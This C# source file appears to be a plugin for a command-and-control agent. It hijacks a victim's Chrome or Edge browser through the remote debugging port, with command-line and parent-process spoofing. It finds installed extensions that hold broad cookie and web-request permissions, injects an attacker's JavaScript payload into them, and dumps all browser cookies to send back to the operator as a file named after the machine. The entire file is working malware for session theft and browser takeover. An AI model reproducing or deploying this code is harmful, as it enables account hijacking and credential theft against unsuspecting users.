using System.Collections.Concurrent;
using System.Reflection;
using System.Text.Json;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using cursed.Finders;

namespace Agent
{
    internal sealed class CursedCookiesOutput
    {
        [JsonPropertyName("filename")]
        public string Filename { get; set; } = string.Empty;

        [JsonPropertyName("bytes")]
        public int Bytes { get; set; }

        [JsonPropertyName("downloaded")]
        public bool Downloaded { get; set; }
    }

    internal sealed class CursedExtensionOutput
    {
        [JsonPropertyName("id")]
        public string Id { get; set; } = string.Empty;

        [JsonPropertyName("title")]
        public string Title { get; set; } = string.Empty;

        [JsonPropertyName("description")]
        public string Description { get; set; } = string.Empty;

        [JsonPropertyName("url")]
        public string Url { get; set; } = string.Empty;

        [JsonPropertyName("parent_id")]
        public string ParentId { get; set; } = string.Empty;

        [JsonPropertyName("devtools_frontend_url")]
        public string DevtoolsFrontendUrl { get; set; } = string.Empty;

        [JsonPropertyName("websocket_debugger_url")]
        public string WebSocketDebuggerUrl { get; set; } = string.Empty;
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(CursedCookiesOutput))]
    [JsonSerializable(typeof(List<CursedExtensionOutput>))]
    [JsonSerializable(typeof(List<ChromeJsonObject>))]
    internal partial class CursedJsonContext : JsonSerializerContext
    {
    }
    public partial class Plugin : IInteractivePlugin, IFilePlugin
    {
        public string Name => "browser-debug";
        private IMessageManager messageManager { get; set; }
        private ISpawner spawner { get; set; }
        private readonly List<string> main_permissions = new List<string> { "<all_urls>", "webRequest", "webRequestBlocking", "cookies", "storage", "declarativeNetRequest" };
        private readonly List<string> main_v3_permissions = new List<string> { "webRequest", "cookies", "storage", "declarativeNetRequest" };
        private readonly List<string> main_v3_host_permissions = new List<string> { "<all_urls>" };
        private readonly List<string> alt_permissions = new List<string> { "http://*/*", "https://*/*", "webRequest", "webRequestBlocking" };
        private ConcurrentDictionary<string, string> cookiesOut = new ConcurrentDictionary<string, string>();
        private CursedConfig config { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.config = new CursedConfig();
            this.messageManager = messageManager;
            this.spawner = spawner;
        }
        public Task Execute(ServerJob job)
        {
            CursedArgs? args;
            try
            {
                args = WireJson.Deserialize<CursedArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse arguments: {e.Message}", "invalid_arguments");
                return Task.CompletedTask;
            }

            if (args is null)
            {
                messageManager.WriteError(job.task.id, "Invalid parameters.", "invalid_arguments");
                return Task.CompletedTask;
            }

            if (args.debug_port > 0)
            {
                this.config.debug_port = args.debug_port.ToString();
            }

            if (args.parent > 0)
            {
                this.config.parent = args.parent;
            }

            if (!string.IsNullOrEmpty(args.payload))
            {
                this.config.payload = args.payload;
            }

            if (!string.IsNullOrEmpty(args.target))
            {
                this.config.target = args.target;
            }

            return Task.CompletedTask;
        }
        public Task HandleNextMessage(ServerTaskingResponse response)
        {
            if (response is null || !this.cookiesOut.TryRemove(response.task_id, out var cookieData))
            {
                return Task.CompletedTask;
            }

            string filename = $"{Environment.MachineName}-cookies.json";
            DownloadTaskResponse dr = new DownloadTaskResponse()
            {
                task_id = response.task_id,
                download = new DownloadTaskResponseData
                {
                    total_chunks = 1,
                    is_screenshot = false,
                    filename = filename,
                    host = "",
                    chunk_num = 1,
                    chunk_data = Misc.Base64Encode(cookieData),
                    file_id = response.file_id,
                },
                user_output = JsonSerializer.Serialize(
                    new CursedCookiesOutput
                    {
                        Filename = filename,
                        Bytes = System.Text.Encoding.UTF8.GetByteCount(cookieData),
                        Downloaded = true,
                    },
                    CursedJsonContext.Default.CursedCookiesOutput),
            };

            this.messageManager.AddTaskResponse(dr.ToJson());
            return Task.CompletedTask;
        }
        public void Interact(InteractMessage message)
        {
            if (message is null)
            {
                return;
            }

            _ = Task.Run(() => HandleInteractAsync(message));
        }
        private async Task HandleInteractAsync(InteractMessage message)
        {
            try
            {
                if (message.message_type == InteractiveMessageType.Exit)
                {
                    ExitSession(message.task_id);
                    return;
                }

                string user_input = Misc.Base64Decode(message.data).TrimEnd(Environment.NewLine.ToCharArray());
                var inputParts = Misc.SplitCommandLine(user_input);
                if (inputParts.Length == 0)
                {
                    return;
                }

                switch (inputParts[0])
                {
                    case "cursed":
                        await this.CursedAsync(this.config.payload, message.task_id);
                        break;
                    case "cookies":
                        await this.TryGetCookiesAsync(message.task_id);
                        break;
                    case "get":
                        if (inputParts.Length < 2)
                            this.GetValue("", message.task_id);
                        else
                            this.GetValue(inputParts[1], message.task_id);
                        break;
                    case "set":
                        if (inputParts.Length < 3)
                        {
                            ReturnOutput("Usage: set <property> <value>", message.task_id);
                            break;
                        }
                        string value = inputParts.Length > 3
                            ? string.Join(" ", inputParts, 2, inputParts.Length - 2)
                            : inputParts[2].TrimStart('"').TrimEnd('"');
                        this.SetConfig(inputParts[1], value, message.task_id);
                        break;
                    case "extensions":
                        var extensions = await GetExtensionsAsync(this.config, message.task_id);
                        var extensionOutputs = extensions.Select(ext => new CursedExtensionOutput
                        {
                            Id = ext.id ?? string.Empty,
                            Title = ext.title ?? string.Empty,
                            Description = ext.description ?? string.Empty,
                            Url = ext.url ?? string.Empty,
                            ParentId = ext.parentId ?? string.Empty,
                            DevtoolsFrontendUrl = ext.devtoolsFrontendUrl ?? string.Empty,
                            WebSocketDebuggerUrl = ext.webSocketDebuggerUrl ?? string.Empty,
                        }).ToList();
                        ReturnOutput(
                            JsonSerializer.Serialize(extensionOutputs, CursedJsonContext.Default.ListCursedExtensionOutput),
                            message.task_id);
                        break;
                    case "inject-js":
                        if (inputParts.Length < 3)
                        {
                            ReturnOutput("Please specify both an ID and a payload", message.task_id);
                            break;
                        }

                        var res = await InjectJsAsync(inputParts[1], inputParts[2], config, message.task_id);
                        if (!string.IsNullOrEmpty(res))
                        {
                            ReturnOutput(res, message.task_id);
                        }
                        break;
                    case "spawn":
                        if (inputParts.Length < 2)
                        {
                            ReturnOutput("Please specify a browser.", message.task_id);
                            break;
                        }

                        if (!await SpawnAsync(inputParts[1], user_input, message.task_id))
                        {
                            ReturnOutput($"Failed to spawn {inputParts[1]}", message.task_id);
                            break;
                        }
                        ReturnOutput($"{inputParts[1]} spawned and listening on port {this.config.debug_port}", message.task_id);
                        break;
                    case "exit":
                        ExitSession(message.task_id);
                        break;
                    case "help":
                        this.messageManager.AddInteractMessage(new InteractMessage()
                        {
                            task_id = message.task_id,
                            data = Misc.Base64Encode(CommandParser.GetHelpText() + Environment.NewLine),
                            message_type = InteractiveMessageType.Output,
                        });
                        break;
                }
            }
            catch (Exception e)
            {
                ReturnOutput($"Error: {e.Message}", message.task_id);
            }
        }
        private async Task CursedAsync(string payload, string task_id)
        {
            ReturnOutput("[+] Getting extensions", task_id);
            var extensions = await GetExtensionsAsync(this.config, task_id);

            if (extensions.Count <= 0)
            {
                ReturnOutput("[!] No extensions found", task_id);
                return;
            }

            ReturnOutput($"[+] Got {extensions.Count} extensions, enumerating for potential injection candidates.", task_id);

            List<ChromeJsonObject> extensionCandidates = new List<ChromeJsonObject>();

            foreach (var extension in extensions)
            {
                var manifest = await GetManifestFromExtensionAsync(extension, task_id);
                if (manifest is null)
                {
                    continue;
                }

                var permissions = GetPermissionsFromManifest(manifest);

                if (permissions.Count == 0)
                {
                    continue;
                }

                if (Misc.CheckListValues(permissions, main_permissions) || Misc.CheckListValues(permissions, alt_permissions))
                {
                    extensionCandidates.Add(extension);
                }
            }

            if (extensionCandidates.Count <= 0)
            {
                ReturnOutput("[!] Didn't find any good extension candidates.", task_id);
                return;
            }

            ReturnOutput($"[+] Found {extensionCandidates.Count} candidates!", task_id);

            if (string.IsNullOrEmpty(payload))
            {
                if (string.IsNullOrEmpty(this.config.target))
                {
                    ReturnOutput("[!] No target specified, and no payload set! Please set one of the options.", task_id);
                    return;
                }
                payload = this.config.GetDefaultPayload();
            }

            ReturnOutput("[+] Injecting our payload", task_id);
            foreach (var extension in extensionCandidates)
            {
                var (injected, response) = await TryInjectJsAsync(extension, payload, task_id);
                if (injected)
                {
                    ReturnOutput("[+] Succesfully injected payload.", task_id);

                    if (this.config.debug)
                    {
                        ReturnOutput(response, task_id);
                    }
                    return;
                }

                ReturnOutput("[!] Failed to inject payload.", task_id);

                if (this.config.debug)
                {
                    ReturnOutput(response, task_id);
                }
            }
        }
        private async Task<bool> TryGetCookiesAsync(string task_id)
        {
            List<ChromeJsonObject> extensions = await GetEverythingAsync(this.config, task_id);

            if (extensions.Count == 0)
            {
                return false;
            }

            string response = await InjectGetAllCookiesAsync(extensions.First(), task_id);

            if (this.config.debug)
            {
                ReturnOutput(response, task_id);
            }

            if (string.IsNullOrEmpty(response))
            {
                ReturnOutput("[!] Failed to inject JS for cookies request", task_id);
                return false;
            }

            try
            {
                using JsonDocument responseJsonDocument = JsonDocument.Parse(response);
                JsonElement responseRoot = responseJsonDocument.RootElement;

                if (responseRoot.TryGetProperty("result", out JsonElement resultElement))
                {
                    ReturnOutput("[+] Returning parsed cookies file", task_id);
                    this.cookiesOut[task_id] = resultElement.GetRawText();
                    StartSendFile(task_id);
                    return true;
                }
            }
            catch
            {
            }

            ReturnOutput("[!] Failed to parse cookies, returning raw output", task_id);
            this.cookiesOut[task_id] = response;
            StartSendFile(task_id);
            return false;
        }
        private async Task<bool> SpawnAsync(string choice, string full_cmdline, string task_id)
        {
            string commandline = string.Empty;

            IFinder finder;
            switch (choice.ToLower())
            {
                case "chrome":
                    finder = new ChromeFinder();
                    break;
                case "edge":
                    finder = new EdgeFinder();
                    break;
                default:
                    finder = new ManualFinder(full_cmdline);
                    break;
            }

            string spoofedcmdline = string.Empty;

            if (!string.IsNullOrEmpty(this.config.spoofed_cmdline))
            {
                spoofedcmdline = $"{finder.FindPath()} {this.config.cmdline}";
            }

            if (!string.IsNullOrEmpty(this.config.cmdline))
            {
                commandline = this.config.cmdline;
            }
            else
            {
                string location = finder.FindPath();

                if (string.IsNullOrEmpty(location))
                {
                    ReturnOutput("[!] Failed to find executable location.", task_id);
                    return false;
                }
                commandline = $"{location} --remote-debugging-port={this.config.debug_port}";
            }

            SpawnOptions opts = new SpawnOptions()
            {
                task_id = task_id,
                commandline = commandline,
                spoofedcommandline = spoofedcmdline,
                output = false,
                parent = this.config.parent
            };

            return await spawner.Spawn(opts);
        }
        private void SetConfig(string choice, string value, string task_id)
        {
            Type type = config.GetType();
            PropertyInfo property = AgentBuildSeed.FindProperty(type, choice);

            if (property is null){
                return;
            }
            
            switch (choice)
            {
                case null:
                    ReturnOutput($"Property '{choice}' not found on type '{type.Name}'.", task_id);
                    return;
                case "parent":
                    if(int.TryParse(value, out var num))
                    {
                        property.SetValue(config, num);
                        ReturnOutput("Set " + choice + " to " + value, task_id);
                        return;
                    }
                    break;
                case "debug":
                    if(bool.TryParse(value, out var flag))
                    {
                        property.SetValue(config, flag);
                        ReturnOutput("Set " + choice + " to " + value, task_id);
                        return;
                    }
                    break;
                default:
                    try
                    {
                        if(property is not null)
                        {
                            property.SetValue(config, value);
                            ReturnOutput("Set " + choice + " to " + value, task_id);
                            return;
                        }

                    }
                    catch
                    {

                    }
                    break;
            }

            ReturnOutput("Invalid value for parameter", task_id);
        }
        private void GetValue(string choice, string task_id)
        {
            switch (choice.ToLower())
            {
                case "":
                case null:
                    foreach (var prop in config.GetType().GetProperties())
                    {
                        string displayName = AgentBuildSeed.OriginalName(prop) ?? prop.Name;
                        object? value = prop.GetValue(config);
                        ReturnOutput(value is null ? $"{displayName}: <empty>" : $"{displayName}: {value}", task_id);
                    }
                    break;
                default:
                    Type type = config.GetType();                    
                    try
                    {
                        var property = AgentBuildSeed.FindProperty(type, choice);
                        if(property is null)
                        {
                            ReturnOutput($"Property '{choice}' not found on type '{type.Name}'.", task_id);
                            return;
                        }

                        var propVal = property.GetValue(config);

                        if(propVal is null)
                        {
                            ReturnOutput($"{choice}: <empty>", task_id);
                            return;
                        }

                        ReturnOutput($"{choice}: {propVal}", task_id);
                    }
                    catch
                    {
                        ReturnOutput($"Property '{choice}' not found on type '{type.Name}'.", task_id);
                    }
                break;

            }
        } 
        private void StartSendFile(string task_id)
        {
            messageManager.AddTaskResponse(new DownloadTaskResponse
            {
                download = new DownloadTaskResponseData()
                {
                    total_chunks = 1,
                    filename = $"{Environment.MachineName}-cookies.json",
                    chunk_num = 0,
                    chunk_data = string.Empty,
                    is_screenshot = false,
                },
                task_id = task_id,
            }.ToJson());
        }
        private void ExitSession(string task_id)
        {
            this.config = new CursedConfig();
            this.messageManager.AddInteractMessage(new InteractMessage()
            {
                task_id = task_id,
                data = Misc.Base64Encode("Exited."),
                message_type = InteractiveMessageType.Exit,
            });
            this.messageManager.WriteComplete(task_id);
        }
        private void ReturnOutput(string message, string task_id)
        {
            this.messageManager.AddInteractMessage(new InteractMessage()
            {
                task_id = task_id,
                data = Misc.Base64Encode(message + Environment.NewLine),
                message_type = InteractiveMessageType.Output,
            });
        }
    }
}
